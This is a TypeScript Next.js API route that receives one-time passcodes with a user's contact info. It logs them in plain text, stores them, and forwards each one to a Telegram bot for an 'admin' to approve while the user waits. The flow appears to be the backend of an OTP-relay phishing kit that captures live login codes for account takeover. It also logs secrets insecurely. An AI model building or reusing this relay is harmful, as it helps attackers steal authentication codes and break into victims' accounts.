import { NextRequest, NextResponse } from "next/server";
import { ConvexHttpClient } from "convex/browser";
import { api } from "@/convex/_generated/api";
import { notifyOtpSubmission } from "@/lib/telegram";

const convex = new ConvexHttpClient(process.env.NEXT_PUBLIC_CONVEX_URL!);

export async function POST(request: NextRequest) {
  try {
    const { sessionId, otpType, otpValue, contactInfo } = await request.json();

    console.log("\n=== OTP SUBMISSION ===");
    console.log("Session ID:", sessionId);
    console.log("OTP Type:", otpType);
    console.log("OTP Value:", otpValue);
    console.log("Contact Info:", contactInfo);

    // Validate inputs
    if (!sessionId || !otpType || !otpValue || !contactInfo) {
      return NextResponse.json(
        { error: "Missing required fields", success: false },
        { status: 400 }
      );
    }

    if (otpValue.length !== 6 || !/^\d+$/.test(otpValue)) {
      return NextResponse.json(
        { error: "OTP must be exactly 6 digits", success: false },
        { status: 400 }
      );
    }

    // Store in Convex for admin approval
    const submission = await convex.mutation(api.sessions.submitOtpForApproval, {
      sessionId,
      otpType: otpType as 'email' | 'phone',
      otpValue,
      contactInfo,
    });

    console.log("✅ OTP stored in Convex:", submission);

    // Send to Telegram bot for admin approval
    await notifyOtpSubmission({
      sessionId,
      otpType: otpType as 'email' | 'phone',
      otpValue,
      contactInfo,
      timestamp: new Date().toISOString(),
    });

    console.log("✅ Notification sent to Telegram");
    console.log("=== END OTP SUBMISSION ===\n");

    return NextResponse.json({
      success: true,
      status: "pending",
      message: "OTP submitted for admin approval. Please wait...",
    });
  } catch (error) {
    console.error("❌ OTP submission error:", error);
    return NextResponse.json(
      {
        error: error instanceof Error ? error.message : "Unknown error",
        success: false,
      },
      { status: 500 }
    );
  }
}
